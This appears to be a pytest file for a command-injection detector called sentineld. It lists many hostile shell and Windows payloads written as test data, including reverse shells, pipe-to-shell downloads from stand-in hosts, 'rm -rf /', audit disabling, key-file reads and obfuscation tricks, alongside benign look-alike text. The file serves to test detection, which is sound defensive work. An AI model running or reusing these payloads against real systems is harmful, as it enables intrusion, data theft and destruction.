"""Command injection as shells really accept it, each form next to ordinary text that resembles it."""
import random
import time

import pytest

from sentineld import Severity, scan_payload, scan_request
from sentineld import signatures as engine


def commands(value, minimum=Severity.MEDIUM):
    return {f.technique for f in scan_payload(value) if f.category == "cmdi" and f.severity >= minimum}


ATTACKS = [
    # a separator and a system tool
    ("8.8.8.8; ps aux", "chained_tool"),
    ("8.8.8.8;find / -perm -4000", "chained_tool"),
    ("a.png && tar -cf /tmp/a.tar /home", "chained_tool"),
    ("x|base64 /home/app/key", "chained_tool"),
    ("x;df -h", "chained_tool"),
    ("x;printenv", "chained_tool"),
    ("x;crontab -l", "chained_tool"),
    ("x||grep -r token /home", "chained_tool"),
    ("x;systemctl stop auditd", "chained_tool"),
    ("x;hostname;id", "chained_tool"),
    ("x;telnet 192.0.2.1", "chained_tool"),
    ("x%0aps aux", "newline_command"),
    ("x%0afind / -name key", "newline_command"),
    ("x%0d%0asudo id", "newline_command"),
    # through another program
    ("sudo -u root whoami", "wrapped_command"),
    ("env whoami", "wrapped_command"),
    ("x;timeout 5 whoami", "wrapped_command"),
    ("time curl http://a.example", "wrapped_command"),
    ("nohup nc 192.0.2.1 80", "wrapped_command"),
    ("sh -c id", "wrapped_command"),
    ("x;A=b curl http://a.example", "wrapped_command"),
    ("x;'curl' http://a.example", "wrapped_command"),
    ('x;"curl" http://a.example', "wrapped_command"),
    # interpreters and pipes
    ("python3 -c 'print(1)'", "inline_code"),
    ("x;perl -e 'print 1'", "inline_code"),
    ("php -r \"echo 1;\"", "inline_code"),
    ("echo aWQ= | base64 -d | sh", "pipe_to_shell"),
    ("x | sh #", "pipe_to_shell"),
    ("curl -s http://a.example/a|python3", "pipe_to_shell"),
    # variables and expansions
    ("a=c;b=at;$a$b /tmp/x", "variable_command"),
    ("alias q=id;q", "variable_command"),
    (r"$'\143\141\164' /tmp/x", "variable_command"),
    ("${PATH:0:1}tmp", "variable_command"),
    ("c$*at /tmp/x", "split_command"),
    ("wh$()oami", "split_command"),
    ("who${x}ami", "split_command"),
    ("ping$() 192.0.2.1", "split_command"),
    ("p^owers^hell", "split_command"),
    ("$(</home/app/key)", "command_substitution"),
    ("${`id`}", "command_substitution"),
    ("x$(hostname)", "command_substitution"),
    ("`whoami`.a.example.com", "command_substitution"),
    ("cat /etc/[h]osts", "shell_glob"),
    ("/b[i]n/ls", "shell_glob"),
    # options that start a program
    ("find . -name x -exec cat {} +", "argument_injection"),
    ("--checkpoint-action=exec=sh", "argument_injection"),
    ("-oProxyCommand=id", "argument_injection"),
    ("awk 'BEGIN{system(\"id\")}'", "argument_injection"),
    # the value is the command
    ("rm -rf /", "command_value"),
    ("ls -la", "command_value"),
    ("cat /home/app/key", "command_value"),
    ("wget http://a.example/a", "command_value"),
    ("nc 192.0.2.1 4444", "command_value"),
    ("ping -c 3 192.0.2.1", "command_value"),
    ("type C:\\inetpub\\web.config", "command_value"),
    # shell syntax
    ("while true; do id; done", "shell_construct"),
    ("x;for i in a b; do cat $i; done", "shell_construct"),
    ("if [ -f /tmp/a ]; then id; fi", "shell_construct"),
    ("x > /var/www/a.php", "shell_construct"),
    ("{,whoami}", "shell_construct"),
    ("nc 192.0.2.1 80 -e /bin/sh", "reverse_shell_hint"),
    ("socat tcp:192.0.2.1:80 exec:sh", "reverse_shell_hint"),
    ("sh -i >& /dev/udp/192.0.2.1/53", "reverse_shell_hint"),
    # Windows
    ("for /l %a in (1,1,5) do ping a", "windows_command"),
    ("if 1 equ 1 ping -n 5 192.0.2.1", "windows_command"),
    ("x& if 1==1 ping -n 5 192.0.2.1", "windows_command"),
    ("%programfiles:~10,1%", "windows_command"),
    ("%COMSPEC% /c dir", "windows_command"),
    ("cmd.exe /q /c dir", "windows_command"),
    ("wmic process list", "windows_command"),
    ("reg query HKLM\\Software", "windows_command"),
    ("powershell -nop -w hidden", "windows_command"),
    ("iwr http://a.example/a -outfile a", "windows_command"),
    ("x;Get-Content C:\\a", "windows_command"),
]


@pytest.mark.parametrize("value, technique", ATTACKS)
def test_attack(value, technique):
    assert technique in commands(value)


@pytest.mark.parametrize("value", [
    "Run `ls` and then `cat` the file", "compile it with `gcc -c src/a.c` first", "use `python -c \"print(1)\"` for a quick test",
    "sort | find | cut | more", "name;hostname;date;uptime", "name|hostname|date", "fruit; find more here",
    "Buy milk; date with Ali; more time", "time id", "time management", "sudo make me a sandwich", "env; time; exec summary",
    "Languages: PHP|C|Java", "a cat & dog; the ip address", "R&D; service - support", "kedi & köpek; saat 5",
    "x=1;y=2;z=x+y", "var a=1; var b=a; $a", "$price = 5; $price", "total=5; $5 off", "price ^2 and x^y", "`date`.format.x",
    "if a == b then stop", 'if (a == b) echo("x");', "if x equals y, echo it", "for x in list; do it well",
    "while true love; do not worry", "a > b and b < c", "size > /home", "date / time; file / name", "more /less",
    "See /etc/nginx/*.conf", "/products/[id]/edit", "/[tm]op/g", "/bin/search?q=1", "/root/a?b=c", "/usr/share/doc",
    'git commit -m "fix"; done', "use -exec carefully", "ping pong -c", "cat lovers", "curl up with a book", "type C or D",
    "wget is a tool, see https://a.example/wget/", "wmic", "reg query about hk", "%PATH%", "get-content of the page",
    "start-process improvement", "text/html;q=0.9,*/*;q=0.8", "session=abc; path=/; secure", "$(this).find('a')", "`${`a`}`",
    "Opera/9.80 (Linux; tr) more/1.0", "alias=ali;x",
])
def test_ordinary_text(value):
    assert commands(value) == set()
    assert not [f for f in scan_request("GET", "/", {"Cookie": value}, "note=" + value) if f.category == "cmdi" and f.severity >= Severity.MEDIUM]


def test_found_in_a_field_of_a_request():
    found = scan_request("POST", "/ping?a=1", None, '{"host": "192.0.2.1; ps aux"}')
    assert "chained_tool" in {f.technique for f in found}


def test_the_quick_check_changes_no_result():
    rng = random.Random(3)
    matchers = [rx for _, rx, _, _ in engine._CMDI if isinstance(rx, engine._Containing)]
    assert matchers
    pieces = [p for value, _ in ATTACKS for p in value.lower().split(" ")]
    values = [v.lower() for v, _ in ATTACKS] + [" ".join(rng.choices(pieces, k=rng.randint(1, 6))) for _ in range(3000)]
    for rx in matchers:
        for v in values:
            assert bool(rx.search(v)) == bool(rx.pattern.search(v)), v


@pytest.mark.parametrize("unit", [
    "; ps ", ";find ", ";find /", "|base64 -d", "| sh ", "curl |", "curl a ", "echo a", "a\nfind ", "\nps ", "sudo ", "sudo -a ", "env sudo ", "sh -c ",
    "timeout 5 ", "python -c ", "perl -a ", "a=b;", "a=b;$", "a=b;$a", ";a=b", "&a=b;c", "alias a=b;", "alias a=", "$'a", "$'\\143", "a$*", "a^", "$()a",
    "``a", "${a}", "$(<", "${`id ", "`id ", "`id`.", "/etc/[", "/bin/a", "/etc/?a", "/etc/*", "find a ", "find -exec ", "-exec a", "awk ", "awk {", "vi -c",
    "git -c a.b=", "ls -a ", "=ls ", "cat -a ", "curl -a ", "nc -a ", "nc 1.1.1.1 ", "cat <<", "{,", "| { ", "while a", "while a; do ", "for a in b", "for a in b; do ",
    "if [ a", "if [[ ]", "> /tmp/", "socat a", "nc a", "nc -e", "sh -i", "for /l ", "for %a in (", "for a:\\a ", "if a equ ", "if a==", "if not a ", "%a:~", "%a",
    "cmd /a ", "wmic /a ", "reg add ", "rundll32 a", "cscript a", "cscript //a ", "msiexec a", "powershell -", "pwsh a", "iwr -a ", "get-content a", "=", "&", "|", "; ",
])
def test_hostile_input_stays_linear(unit):
    start = time.perf_counter()
    scan_payload(unit * (100_000 // len(unit)))
    assert time.perf_counter() - start < 2
